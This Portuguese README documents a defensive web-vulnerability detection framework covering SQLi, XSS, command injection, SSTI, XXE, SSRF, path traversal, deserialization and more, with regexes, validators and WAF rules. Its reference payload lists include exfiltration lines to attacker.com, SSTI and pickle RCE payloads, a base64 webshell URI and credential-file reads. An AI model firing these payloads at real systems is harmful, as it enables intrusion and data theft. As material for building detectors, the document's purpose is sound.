# 🛡️ WebVulnDetect — Detecção de Vulnerabilidades em Aplicações Web

> Framework educacional e de referência para construção de **parsers, validadores e regras de detecção** contra as principais classes de vulnerabilidades em aplicações web.  
> Baseado em OWASP Top 10, CWE, e pesquisa de segurança ofensiva/defensiva.

---

## 📋 Índice

- [Visão Geral](#visão-geral)
- [Arquitetura de Detecção](#arquitetura-de-detecção)
- [1. SQL Injection (SQLi)](#1-sql-injection-sqli)
- [2. Cross-Site Scripting (XSS)](#2-cross-site-scripting-xss)
- [3. Command Injection (OS Injection)](#3-command-injection-os-injection)
- [4. Server-Side Template Injection (SSTI)](#4-server-side-template-injection-ssti)
- [5. XML External Entity (XXE)](#5-xml-external-entity-xxe)
- [6. Server-Side Request Forgery (SSRF)](#6-server-side-request-forgery-ssrf)
- [7. Path Traversal / LFI / RFI](#7-path-traversal--lfi--rfi)
- [8. Insecure Deserialization](#8-insecure-deserialization)
- [9. LDAP Injection](#9-ldap-injection)
- [10. HTTP Header Injection](#10-http-header-injection)
- [11. WebSocket Injection](#11-websocket-injection)
- [12. GraphQL Injection](#12-graphql-injection)
- [Técnicas de Bypass e Como Detectá-las](#técnicas-de-bypass-e-como-detectá-las)
- [Construindo Regras e Parsers](#construindo-regras-e-parsers)
- [WAF — Implementação de Regras](#waf--implementação-de-regras)
- [Referências](#referências)

---

## Visão Geral

Este repositório documenta padrões de ataque para que engenheiros de segurança possam construir sistemas de **detecção, validação e bloqueio** eficazes. Cada seção inclui:

- Conceito da vulnerabilidade
- Payloads de referência (para calibrar detectores e testar regras)
- Padrões regex de detecção
- Como construir validadores e parsers
- Variantes com bypass/ofuscação e como cobri-las nas regras

> ⚠️ **Uso responsável:** Este material destina-se a times de segurança, desenvolvedores e estudantes. Testar técnicas descritas aqui em sistemas sem autorização é ilegal.

---

## Arquitetura de Detecção

```
Entrada do Usuário
       │
       ▼
┌─────────────────────┐
│  Normalização       │  ← decodifica URL, HTML entities, unicode, base64
└────────┬────────────┘
         │
         ▼
┌─────────────────────┐
│  Tokenização        │  ← quebra em tokens (palavras-chave, operadores, strings)
└────────┬────────────┘
         │
         ▼
┌─────────────────────┐
│  Análise Léxica     │  ← detecta padrões suspeitos por classe
└────────┬────────────┘
         │
         ▼
┌─────────────────────┐
│  Motor de Regras    │  ← aplica regex + lógica contextual
└────────┬────────────┘
         │
         ▼
┌─────────────────────┐
│  Score / Decisão    │  ← bloquear / alertar / logar
└─────────────────────┘
```

### Princípio fundamental: Normalizar antes de validar

Nunca valide a entrada bruta. Atacantes usam camadas de codificação para enganar filtros simples:

```python
# Exemplo: pipeline de normalização em Python
import urllib.parse, html, base64, re

def normalize(input_str: str) -> str:
    s = input_str
    # Múltiplos rounds de URL decode
    for _ in range(3):
        decoded = urllib.parse.unquote(s)
        if decoded == s:
            break
        s = decoded
    # HTML entity decode
    s = html.unescape(s)
    # Remove null bytes e caracteres de controle
    s = re.sub(r'[\x00-\x08\x0b\x0c\x0e-\x1f\x7f]', '', s)
    # Normaliza unicode (ex: ／→/, ＜→<)
    import unicodedata
    s = unicodedata.normalize('NFKC', s)
    return s
```

---

## 1. SQL Injection (SQLi)

### Conceito

Ocorre quando dados do usuário são concatenados diretamente em queries SQL sem sanitização, permitindo manipulação da lógica do banco de dados.

### Categorias

| Tipo | Descrição |
|---|---|
| In-band (Error-based) | Retorna erros SQL visíveis na resposta |
| In-band (Union-based) | Usa UNION para extrair dados |
| Blind Boolean-based | Inferência por respostas verdadeiro/falso |
| Blind Time-based | Inferência por tempo de resposta (SLEEP, WAITFOR) |
| Out-of-band | Exfiltração via DNS/HTTP (xp_cmdshell, UTL_HTTP) |

### Payloads de Referência (para calibrar detectores)

```sql
-- Básicos (detecção simples)
'
''
`
')
"))

-- Bypass de autenticação
' OR '1'='1
' OR 1=1--
admin'--
' OR 'x'='x

-- Union-based
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT username,password FROM users--

-- Error-based (MySQL)
' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--
' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(VERSION(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--

-- Time-based blind
'; WAITFOR DELAY '0:0:5'--          -- SQL Server
'; SELECT SLEEP(5)--                -- MySQL
'; SELECT pg_sleep(5)--             -- PostgreSQL

-- Stacked queries
'; INSERT INTO users VALUES('hacker','pass')--
'; DROP TABLE users--

-- Out-of-band (SQL Server)
'; EXEC xp_cmdshell('nslookup attacker.com')--
```

### Regex de Detecção

```python
import re

SQLI_PATTERNS = [
    # Comentários SQL
    r'(--|#|\/\*)',
    # Operadores de comparação com aspas
    r"'\s*(or|and)\s*'?\d",
    r"'\s*(or|and)\s+\d+\s*=\s*\d+",
    # Palavras-chave SQL comuns em contexto suspeito
    r'\b(union\s+select|insert\s+into|drop\s+table|exec\s*\(|xp_cmdshell)\b',
    # Funções de tempo (blind SQLi)
    r'\b(sleep|waitfor\s+delay|pg_sleep|benchmark)\s*\(',
    # Funções de extração
    r'\b(extractvalue|updatexml|load_file|into\s+outfile)\b',
    # Múltiplas aspas (tentativa de escape)
    r"'{2,}",
]

def detect_sqli(user_input: str) -> dict:
    normalized = normalize(user_input)
    lower = normalized.lower()
    matches = []
    for pattern in SQLI_PATTERNS:
        if re.search(pattern, lower, re.IGNORECASE):
            matches.append(pattern)
    return {
        "detected": len(matches) > 0,
        "score": len(matches),
        "patterns_matched": matches,
    }
```

### Validador (Allowlist — mais seguro que blocklist)

```python
def validate_integer_id(value: str) -> bool:
    """IDs numéricos: aceita apenas dígitos."""
    return bool(re.fullmatch(r'\d{1,10}', value.strip()))

def validate_username(value: str) -> bool:
    """Usuários: apenas alfanumérico + underscore, 3-32 chars."""
    return bool(re.fullmatch(r'[a-zA-Z0-9_]{3,32}', value.strip()))

def validate_email(value: str) -> bool:
    pattern = r'^[a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}$'
    return bool(re.fullmatch(pattern, value.strip()))
```

### Prevenção

```python
# ✅ Correto: Prepared Statements / Parameterized Queries
cursor.execute("SELECT * FROM users WHERE id = %s AND name = %s", (user_id, name))

# ✅ ORM com escape automático (SQLAlchemy)
user = db.session.query(User).filter(User.id == user_id).first()

# ❌ Errado: concatenação direta
query = f"SELECT * FROM users WHERE id = {user_id}"  # NUNCA FAÇA ISSO
```

---

## 2. Cross-Site Scripting (XSS)

### Conceito

Injeção de scripts maliciosos que executam no navegador de outros usuários. Permite roubo de cookies, hijacking de sessão, phishing e keylogging.

### Categorias

| Tipo | Descrição |
|---|---|
| Reflected | Payload refletido na resposta imediata |
| Stored | Payload armazenado no banco e exibido a outros usuários |
| DOM-based | Manipulação do DOM via JavaScript do cliente |
| Blind | Executa em painel admin ou contexto não visível ao atacante |

### Payloads de Referência

```html
<!-- Básicos -->
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>

<!-- Bypass de filtros simples (para detectores avançados) -->
<ScRiPt>alert(1)</ScRiPt>
<script >alert(1)</script>
<<script>alert(1)//<</script>
<img src="x" onerror="&#97;lert(1)">
<img src=x onerror=eval(atob('YWxlcnQoMSk='))>

<!-- Event handlers alternativos -->
<body onpageshow=alert(1)>
<input autofocus onfocus=alert(1)>
<select autofocus onfocus=alert(1)>
<video src=_ onloadstart=alert(1)>
<details open ontoggle=alert(1)>

-- Contexto de atributo
" onmouseover="alert(1)
' onmouseover='alert(1)

-- Contexto de URL
javascript:alert(1)
data:text/html,<script>alert(1)</script>

-- CSS-based
<style>@import'javascript:alert(1)'</style>
<div style="background:url(javascript:alert(1))">

-- Template literals (DOM XSS)
${alert(1)}
{{constructor.constructor('alert(1)')()}}
```

### Regex de Detecção

```python
XSS_PATTERNS = [
    # Tags script
    r'<\s*script[\s>]',
    r'<\s*/\s*script\s*>',
    # Event handlers
    r'\bon\w+\s*=',
    # javascript: URI
    r'javascript\s*:',
    # data: URI com html
    r'data\s*:\s*text/html',
    # Eval e funções perigosas
    r'\b(eval|setTimeout|setInterval|Function)\s*\(',
    # Tags HTML perigosas
    r'<\s*(iframe|object|embed|form|base|link|meta|svg|math)',
    # atob / btoa (ofuscação base64)
    r'\b(atob|btoa)\s*\(',
    # Template injection Angular/Vue
    r'\{\{.*\}\}',
    r'\$\{.*\}',
]
```

### HTML Sanitizer (Python — bleach)

```python
import bleach

ALLOWED_TAGS = ['b', 'i', 'u', 'em', 'strong', 'p', 'br', 'ul', 'ol', 'li']
ALLOWED_ATTRIBUTES = {}  # Nenhum atributo permitido por padrão

def sanitize_html(raw_html: str) -> str:
    return bleach.clean(
        raw_html,
        tags=ALLOWED_TAGS,
        attributes=ALLOWED_ATTRIBUTES,
        strip=True,
        strip_comments=True,
    )

# Output encoding por contexto
def encode_for_html(value: str) -> str:
    return (value
        .replace('&', '&amp;')
        .replace('<', '&lt;')
        .replace('>', '&gt;')
        .replace('"', '&quot;')
        .replace("'", '&#x27;'))

def encode_for_js(value: str) -> str:
    import json
    return json.dumps(value)  # Escapa corretamente para contexto JS
```

---

## 3. Command Injection (OS Injection)

### Conceito

Dados do usuário são passados para funções que executam comandos no sistema operacional, permitindo execução arbitrária de comandos.

### Payloads de Referência

```bash
# Separadores de comandos
; ls -la
& whoami
| id
|| cat /etc/passwd
&& uname -a
`id`
$(id)

# Redirecionamento
; cat /etc/passwd > /tmp/out
; curl http://attacker.com/$(whoami)

# Newline injection
%0a id
%0d%0a whoami

# Espaços alternativos (bypass de filtros)
{ls,-la}
$IFS          # Internal Field Separator no bash
cat${IFS}/etc/passwd
{cat,/etc/passwd}

# Variáveis para bypass
$'l's'        # shell quoting
l\s           # escape de caractere
'l''s'
```

### Regex de Detecção

```python
CMD_INJECTION_PATTERNS = [
    # Separadores de comando
    r'[;&|`]',
    # Substituição de comando
    r'\$\s*\(',
    r'`[^`]+`',
    # Comandos Unix sensíveis
    r'\b(cat|ls|id|whoami|uname|wget|curl|nc|netcat|bash|sh|python|perl|ruby|php)\b',
    # Redirecionamento
    r'[><]{1,2}',
    # Newline injection
    r'(%0a|%0d|\r|\n)',
    # Path traversal em comandos
    r'/etc/(passwd|shadow|hosts)',
    r'/proc/\w+',
    # Windows
    r'\b(cmd|powershell|wscript|cscript)\b',
    r'%COMSPEC%',
]
```

### Prevenção

```python
import subprocess
import shlex

# ✅ Correto: lista de argumentos (sem shell=True)
def run_safe(filename: str) -> str:
    # Validar antes de usar
    if not re.fullmatch(r'[a-zA-Z0-9_\-\.]{1,64}', filename):
        raise ValueError("Nome de arquivo inválido")
    result = subprocess.run(
        ['file', '--', filename],   # Lista, nunca string
        capture_output=True,
        text=True,
        timeout=5,
        shell=False,                # NUNCA shell=True com input do usuário
    )
    return result.stdout

# ❌ Errado
os.system(f"file {user_input}")           # VULNERÁVEL
subprocess.run(f"file {user_input}", shell=True)  # VULNERÁVEL
```

---

## 4. Server-Side Template Injection (SSTI)

### Conceito

O input do usuário é renderizado diretamente pelo motor de templates, permitindo execução de código no servidor.

### Payloads por Motor de Template

```
# Detecção genérica (mathematical probing)
{{7*7}}          → 49  (Jinja2, Twig)
${7*7}           → 49  (Freemarker, Thymeleaf)
<%= 7*7 %>       → 49  (ERB/Ruby)
#{7*7}           → 49  (Pebble)
*{7*7}           → 49  (Thymeleaf Spring)
{{7*'7'}}        → 7777777  (Jinja2)
                 → 49      (Twig)

# Jinja2 (Python) — escalada para RCE
{{config}}
{{config.items()}}
{{''.__class__.__mro__[1].__subclasses__()}}
{{''.__class__.__mro__[1].__subclasses__()[396]('id',shell=True,stdout=-1).communicate()}}

# Freemarker (Java)
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}

# Twig (PHP)
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}

# ERB (Ruby)
<%= `id` %>
<%= system("id") %>
```

### Regex de Detecção

```python
SSTI_PATTERNS = [
    r'\{\{.*\}\}',          # Jinja2, Twig, Handlebars
    r'\$\{.*\}',            # Freemarker, EL
    r'<%.*%>',              # ERB, JSP
    r'#\{.*\}',             # Pebble, Ruby string interpolation
    r'\*\{.*\}',            # Thymeleaf
    r'\[\[.*\]\]',          # Thymeleaf inline
    # Palavras-chave de exploração
    r'__class__|__mro__|__subclasses__',
    r'\.getClass\(\)|\.forName\(',
    r'freemarker\.template',
]
```

---

## 5. XML External Entity (XXE)

### Conceito

Parsers XML que processam entidades externas permitem leitura de arquivos locais, SSRF e DoS via "Billion Laughs".

### Payloads de Referência

```xml
<!-- Leitura de arquivo local -->
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>

<!-- SSRF via XXE -->
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<root>&xxe;</root>

<!-- Blind XXE via OOB (DNS) -->
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY % ext SYSTEM "http://attacker.com/evil.dtd">
  %ext;
]>
<root/>

<!-- DoS: Billion Laughs -->
<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
]>
<lolz>&lol3;</lolz>
```

### Detecção e Prevenção

```python
# Regex para detectar DOCTYPE e entidades externas
XXE_PATTERNS = [
    r'<!DOCTYPE\s+\w+\s+\[',
    r'<!ENTITY\s+\w+\s+SYSTEM',
    r'<!ENTITY\s+\w+\s+PUBLIC',
    r'SYSTEM\s+"(file|http|ftp|php|expect|glob)://',
    r'&\w+;',  # Referência a entidade
]

# Prevenção: Desabilitar DTD no parser
import defusedxml.ElementTree as ET  # Biblioteca segura

# ✅ defusedxml bloqueia XXE automaticamente
tree = ET.parse(xml_file)

# Ou via lxml com configuração explícita
from lxml import etree
parser = etree.XMLParser(
    resolve_entities=False,
    no_network=True,
    dtd_validation=False,
    load_dtd=False,
)
```

---

## 6. Server-Side Request Forgery (SSRF)

### Conceito

O servidor faz requisições HTTP a partir de input do usuário, permitindo acesso a serviços internos, metadata de cloud e bypass de firewalls.

### Payloads de Referência

```
# Acesso a metadata de cloud
http://169.254.169.254/latest/meta-data/         # AWS
http://metadata.google.internal/                 # GCP
http://169.254.169.254/metadata/v1/              # DigitalOcean

# Serviços internos
http://localhost/admin
http://127.0.0.1:8080
http://0.0.0.0:22
http://[::1]/

# Bypass de filtros de IP
http://2130706433/           # 127.0.0.1 em decimal
http://0x7f000001/           # 127.0.0.1 em hex
http://127.1/                # Forma curta
http://0177.0.0.1/           # Octal

# Esquemas alternativos
file:///etc/passwd
dict://localhost:6379/info    # Redis
gopher://localhost:25/_HELO   # SMTP
ftp://attacker.com/file

# DNS Rebinding
http://attacker.com/ → resolve para 127.0.0.1 após validação
```

### Validador de URL

```python
import ipaddress
import socket
from urllib.parse import urlparse

BLOCKED_NETWORKS = [
    ipaddress.ip_network('127.0.0.0/8'),
    ipaddress.ip_network('10.0.0.0/8'),
    ipaddress.ip_network('172.16.0.0/12'),
    ipaddress.ip_network('192.168.0.0/16'),
    ipaddress.ip_network('169.254.0.0/16'),   # Link-local / metadata
    ipaddress.ip_network('::1/128'),
    ipaddress.ip_network('fc00::/7'),
]

ALLOWED_SCHEMES = {'https', 'http'}
ALLOWED_PORTS = {80, 443}

def validate_url_for_fetch(url: str) -> bool:
    try:
        parsed = urlparse(url)
        if parsed.scheme not in ALLOWED_SCHEMES:
            return False
        port = parsed.port or (443 if parsed.scheme == 'https' else 80)
        if port not in ALLOWED_PORTS:
            return False
        # Resolve DNS e verifica IP resultante
        ip = socket.gethostbyname(parsed.hostname)
        ip_obj = ipaddress.ip_address(ip)
        for network in BLOCKED_NETWORKS:
            if ip_obj in network:
                return False
        return True
    except Exception:
        return False
```

---

## 7. Path Traversal / LFI / RFI

### Conceito

Manipulação de caminhos de arquivo para acessar diretórios fora do escopo permitido (LFI) ou incluir arquivos remotos (RFI).

### Payloads de Referência

```
# Path traversal básico
../../../../etc/passwd
..\..\..\windows\win.ini

# URL-encoded
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
%252e%252e%252f                        # Double encoding
%c0%ae%c0%ae/                          # Overlong UTF-8

# Null byte (bypass de extensão — PHP legacy)
../../../../etc/passwd%00.jpg
../../../../etc/passwd\x00.php

# LFI para Log Poisoning (escalada para RCE)
/var/log/apache2/access.log
/proc/self/environ
/proc/self/fd/0

# PHP Wrappers (LFI avançado)
php://filter/convert.base64-encode/resource=index.php
php://input
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=
expect://id

# RFI
http://attacker.com/shell.php
\\attacker.com\share\shell.php   # Windows UNC
```

### Regex e Validação

```python
TRAVERSAL_PATTERNS = [
    r'\.\.[/\\]',                   # ../  ou ..\
    r'%2e%2e[%2f%5c]',             # URL encoded
    r'%252e%252e',                  # Double encoded
    r'[\x00]',                      # Null byte
    r'(php|data|expect|zip|phar)://',  # PHP wrappers
    r'/proc/(self|[0-9]+)/',
    r'/etc/(passwd|shadow|hosts|crontab)',
    r'\\\\[a-zA-Z0-9]+\\',         # UNC path
]

def safe_join(base_dir: str, user_path: str) -> str:
    """Garante que o path resultante está dentro do diretório base."""
    import os
    base = os.path.realpath(base_dir)
    target = os.path.realpath(os.path.join(base, user_path))
    if not target.startswith(base + os.sep):
        raise ValueError(f"Path traversal detectado: {user_path}")
    return target
```

---

## 8. Insecure Deserialization

### Conceito

Objetos serializados fornecidos pelo usuário são desserializados sem validação, podendo resultar em execução de código, modificação de objetos e DoS.

### Payloads de Referência

```python
# Python pickle — NUNCA desserializar input não confiável
import pickle, os

class Exploit(object):
    def __reduce__(self):
        return (os.system, ('id',))

payload = pickle.dumps(Exploit())

# Java (ysoserial gadget chains)
# Base64 de payloads gerados com ysoserial:
# CommonsCollections1, CommonsCollections6, Spring1, etc.
# rO0AB... (começa com magic bytes Java serialization)

# PHP Object Injection
# O:4:"User":2:{s:4:"name";s:5:"admin";s:4:"role";s:5:"admin";}
```

### Detecção

```python
DESERIAL_PATTERNS = [
    # Magic bytes Python pickle em base64
    r'^gAS',
    r'^80[0-9a-f]',   # Pickle opcode hex
    # Magic bytes Java serialization (base64)
    r'^rO0AB',
    # PHP serialize
    r'O:\d+:"[a-zA-Z]+":',
    r'a:\d+:\{',
    # YAML deserialization
    r'!!python/object',
    r'!!java.lang',
]

# Prevenção: assinatura criptográfica
import hmac, hashlib

SECRET = b'sua_chave_secreta_longa'

def serialize_safe(obj) -> str:
    import json, base64
    data = json.dumps(obj).encode()
    sig = hmac.new(SECRET, data, hashlib.sha256).hexdigest()
    return base64.b64encode(data).decode() + '.' + sig

def deserialize_safe(token: str) -> dict:
    import json, base64
    parts = token.split('.', 1)
    if len(parts) != 2:
        raise ValueError("Token inválido")
    data = base64.b64decode(parts[0])
    expected_sig = hmac.new(SECRET, data, hashlib.sha256).hexdigest()
    if not hmac.compare_digest(parts[1], expected_sig):
        raise ValueError("Assinatura inválida — possível adulteração")
    return json.loads(data)
```

---

## 9. LDAP Injection

### Conceito

Input do usuário inserido em queries LDAP sem escape permite bypass de autenticação e extração de dados do diretório.

### Payloads de Referência

```
# Bypass de autenticação
*)(uid=*))(|(uid=*
admin)(&)
*)(|(password=*)
)(|(objectclass=*

# Extração de atributos
*(|(mail=*))
*)(|(cn=*
```

### Sanitização

```python
def escape_ldap(value: str) -> str:
    """Escapa caracteres especiais LDAP conforme RFC 4515."""
    replacements = {
        '\\': r'\5c', '*': r'\2a', '(': r'\28',
        ')': r'\29', '\x00': r'\00',
    }
    for char, escaped in replacements.items():
        value = value.replace(char, escaped)
    return value

def escape_ldap_dn(value: str) -> str:
    """Escapa DN components conforme RFC 4514."""
    special = r',+="<>;\\#\x00'
    result = ''
    for char in value:
        if char in special:
            result += '\\' + char
        else:
            result += char
    return result
```

---

## 10. HTTP Header Injection

### Conceito

Input do usuário inserido em headers HTTP permite response splitting, XSS via header e redirect aberto.

### Payloads de Referência

```
# CRLF Injection / Response Splitting
value\r\nSet-Cookie: session=attacker
value%0d%0aSet-Cookie: admin=true
value%0aContent-Type: text/html\r\n\r\n<script>alert(1)</script>

# Host Header Injection (Password Reset Poisoning)
Host: attacker.com
Host: legitimate.com.attacker.com

# X-Forwarded-For Spoofing
X-Forwarded-For: 127.0.0.1
X-Real-IP: ::1
```

### Detecção e Sanitização

```python
HEADER_INJECTION_PATTERNS = [
    r'[\r\n]',           # CRLF
    r'%0[dD]',           # CR encoded
    r'%0[aA]',           # LF encoded
    r'%0[dD]%0[aA]',     # CRLF encoded
]

def sanitize_header_value(value: str) -> str:
    """Remove caracteres de controle de valores de header."""
    cleaned = re.sub(r'[\r\n\x00]', '', value)
    if cleaned != value:
        raise ValueError(f"Header injection detectado: {repr(value)}")
    return cleaned
```

---

## 11. WebSocket Injection

### Conceito

Mensagens WebSocket não validadas podem conter payloads de injeção, especialmente em aplicações que repassam dados a bancos, shells ou outros clientes.

### Pontos de Atenção

```javascript
// Mensagens WebSocket devem ser tratadas como input não confiável
ws.on('message', (data) => {
    // ❌ ERRADO: repassar direto para execução
    eval(data);
    db.query(data);
    
    // ✅ CORRETO: validar estrutura e conteúdo
    let msg;
    try {
        msg = JSON.parse(data);
    } catch {
        ws.close(1008, 'Invalid JSON');
        return;
    }
    
    if (!['chat', 'ping', 'status'].includes(msg.type)) {
        ws.close(1008, 'Invalid message type');
        return;
    }
    
    // Sanitizar campos antes de usar
    const safeText = sanitizeHtml(msg.text);
    broadcast({ type: 'chat', text: safeText, user: msg.user });
});
```

---

## 12. GraphQL Injection

### Conceito

APIs GraphQL podem ser vulneráveis a injeção em argumentos, introspection abuse, DoS por queries complexas e batch attacks.

### Payloads de Referência

```graphql
# Introspection (descoberta de schema)
{ __schema { types { name fields { name } } } }

# Batch attack (múltiplas queries em uma request)
[
  {"query": "{ user(id: 1) { password } }"},
  {"query": "{ user(id: 2) { password } }"}
]

# Deeply nested query (DoS)
{ user { friends { friends { friends { friends { name } } } } } }

# Argument injection (se passar para SQL/OS)
{ user(name: "' OR 1=1--") { id } }
```

### Mitigações

```python
# 1. Desabilitar introspection em produção
GRAPHQL_CONFIG = {
    "introspection": os.getenv('ENV') != 'production',
}

# 2. Limitar profundidade de query
from graphql import build_ast_schema, parse

def get_query_depth(node, depth=0) -> int:
    if not hasattr(node, 'selection_set') or not node.selection_set:
        return depth
    return max(
        get_query_depth(sel, depth + 1)
        for sel in node.selection_set.selections
    )

MAX_DEPTH = 5

def validate_query_depth(query_str: str) -> bool:
    doc = parse(query_str)
    for definition in doc.definitions:
        if get_query_depth(definition) > MAX_DEPTH:
            return False
    return True

# 3. Rate limiting por IP e por operação
from functools import lru_cache
import time

request_counts = {}

def rate_limit(ip: str, max_req: int = 100, window: int = 60) -> bool:
    now = time.time()
    key = f"{ip}:{int(now // window)}"
    count = request_counts.get(key, 0) + 1
    request_counts[key] = count
    return count <= max_req
```

---

## Técnicas de Bypass e Como Detectá-las

Esta seção documenta técnicas usadas para evadir filtros simples — fundamental para construir detectores robustos que cubram essas variantes.

### 1. Encoding

| Técnica | Exemplo | Como Detectar |
|---|---|---|
| URL Encoding | `%3Cscript%3E` | Múltiplos rounds de URL decode antes de validar |
| Double URL Encoding | `%253Cscript%253E` | Decodificar recursivamente |
| HTML Entities | `&lt;script&gt;` | html.unescape() antes de validar |
| Unicode | `\u003cscript\u003e` | Normalização NFKC |
| Base64 | `PHNjcmlwdD4=` | Detectar e decodificar padrões base64 |
| Hex | `\x3cscript\x3e` | Converter escapes hex |
| Octal | `\074script\076` | Converter escapes octal |

```python
def decode_all_layers(value: str) -> str:
    """Tenta decodificar múltiplas camadas de encoding."""
    import urllib.parse, html, base64, re, unicodedata

    s = value
    for _ in range(5):  # Máximo 5 camadas
        prev = s
        s = urllib.parse.unquote(s)
        s = html.unescape(s)
        # Unicode escapes
        s = re.sub(r'\\u([0-9a-fA-F]{4})',
                   lambda m: chr(int(m.group(1), 16)), s)
        # Hex escapes
        s = re.sub(r'\\x([0-9a-fA-F]{2})',
                   lambda m: chr(int(m.group(1), 16)), s)
        s = unicodedata.normalize('NFKC', s)
        if s == prev:
            break
    return s
```

### 2. Case Manipulation

```
<ScRiPt>          → normalizar para lowercase antes de validar
SeLeCt * FrOm     → .lower() no input antes de aplicar regex
uNiOn SeLeCt       
```

### 3. Comentários e Whitespace

```sql
-- SQL: comentários como separadores
SE/**/LECT * FR/**/OM users
SELECT/*!32302 * */FROM users    -- Conditional comment MySQL

-- Whitespace alternativo
SELECT%09*%09FROM%09users       -- Tab
SELECT%0a*%0aFROM%0ausers       -- Newline
```

```python
def remove_sql_comments(s: str) -> str:
    s = re.sub(r'/\*.*?\*/', ' ', s, flags=re.DOTALL)  # /* */
    s = re.sub(r'--[^\n]*', ' ', s)                    # --
    s = re.sub(r'#[^\n]*', ' ', s)                     # #
    # Normaliza whitespace
    s = re.sub(r'[\s\t\n\r]+', ' ', s)
    return s.strip()
```

### 4. Concatenação e String Splitting

```sql
-- MySQL
CONCAT('se','lect')
'se'+'lect'             -- SQL Server

-- JavaScript
eval('al'+'ert(1)')
eval(atob('YWxlcnQoMSk='))
[].constructor.constructor('alert(1)')()
```

### 5. Null Bytes e Caracteres de Controle

```python
def strip_control_chars(s: str) -> str:
    return re.sub(r'[\x00-\x08\x0b\x0c\x0e-\x1f\x7f\x80-\x9f]', '', s)
```

### 6. Homoglyphs (Caracteres Similares)

```
аdmin   ← 'а' é cirílico, não 'a' latino
ⓐdmin   ← unicode circled letter
ＡＤＭＩＮstring  ← fullwidth characters
```

```python
import unicodedata

def normalize_homoglyphs(s: str) -> str:
    return unicodedata.normalize('NFKD', s).encode('ascii', 'ignore').decode('ascii')
```

---

## Construindo Regras e Parsers

### Parser Multi-camada

```python
class InputValidator:
    def __init__(self, context: str = 'html'):
        self.context = context
        self.patterns = self._load_patterns()

    def _load_patterns(self) -> dict:
        return {
            'sqli': SQLI_PATTERNS,
            'xss': XSS_PATTERNS,
            'cmd': CMD_INJECTION_PATTERNS,
            'ssti': SSTI_PATTERNS,
            'traversal': TRAVERSAL_PATTERNS,
            'xxe': XXE_PATTERNS,
            'ssrf': SSRF_PATTERNS if hasattr(self, 'SSRF_PATTERNS') else [],
        }

    def validate(self, raw_input: str) -> dict:
        # Etapa 1: Normalização
        normalized = decode_all_layers(raw_input)
        normalized = strip_control_chars(normalized)
        normalized = remove_sql_comments(normalized)
        lower = normalized.lower()

        results = {
            'original': raw_input,
            'normalized': normalized,
            'threats': {},
            'total_score': 0,
            'blocked': False,
        }

        # Etapa 2: Matching por categoria
        for category, patterns in self.patterns.items():
            matches = []
            for pattern in patterns:
                if re.search(pattern, lower, re.IGNORECASE):
                    matches.append(pattern)
            if matches:
                results['threats'][category] = {
                    'matches': len(matches),
                    'patterns': matches,
                }
                results['total_score'] += len(matches)

        # Etapa 3: Decisão
        results['blocked'] = results['total_score'] >= 2

        return results
```

### Sistema de Scoring

```python
THREAT_WEIGHTS = {
    'sqli': 3,
    'cmd': 5,     # Alto risco
    'ssti': 5,    # Alto risco
    'xss': 2,
    'traversal': 4,
    'xxe': 4,
    'ssrf': 3,
}

BLOCK_THRESHOLD = 4

def score_request(threats: dict) -> int:
    return sum(
        THREAT_WEIGHTS.get(cat, 1) * info['matches']
        for cat, info in threats.items()
    )
```

---

## WAF — Implementação de Regras

### Middleware Flask

```python
from flask import Flask, request, jsonify, abort
import logging

app = Flask(__name__)
validator = InputValidator()
logger = logging.getLogger('waf')

@app.before_request
def waf_check():
    inputs_to_check = list(request.args.values()) + \
                      list(request.form.values()) + \
                      [request.data.decode('utf-8', errors='ignore')]

    for value in inputs_to_check:
        result = validator.validate(value)
        if result['blocked']:
            logger.warning(
                f"WAF BLOCK | IP={request.remote_addr} "
                f"| Path={request.path} "
                f"| Score={result['total_score']} "
                f"| Threats={list(result['threats'].keys())} "
                f"| Input={repr(result['original'][:100])}"
            )
            abort(400, description="Request bloqueada pelo WAF")
```

### Regras ModSecurity (NGINX/Apache)

```apache
# Regra básica SQLi
SecRule ARGS "@rx (?i)(union\s+select|insert\s+into|drop\s+table)" \
    "id:1001,phase:2,deny,status:400,msg:'SQLi detectado'"

# Regra XSS
SecRule ARGS "@rx (?i)(<script|javascript:|on\w+=)" \
    "id:1002,phase:2,deny,status:400,msg:'XSS detectado'"

# Regra Path Traversal
SecRule ARGS "@rx \.\./" \
    "id:1003,phase:2,deny,status:400,msg:'Path traversal detectado'"
```

### Headers de Segurança

```python
@app.after_request
def security_headers(response):
    response.headers['Content-Security-Policy'] = (
        "default-src 'self'; "
        "script-src 'self'; "
        "object-src 'none'; "
        "base-uri 'self';"
    )
    response.headers['X-Content-Type-Options'] = 'nosniff'
    response.headers['X-Frame-Options'] = 'DENY'
    response.headers['Strict-Transport-Security'] = 'max-age=63072000; includeSubDomains'
    response.headers['Referrer-Policy'] = 'strict-origin-when-cross-origin'
    response.headers['Permissions-Policy'] = 'camera=(), microphone=(), geolocation=()'
    return response
```

---

## Referências

- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [OWASP Testing Guide v4.2](https://owasp.org/www-project-web-security-testing-guide/)
- [PortSwigger Web Security Academy](https://portswigger.net/web-security)
- [CWE — Common Weakness Enumeration](https://cwe.mitre.org/)
- [OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org/)
- [ModSecurity CRS](https://coreruleset.org/)
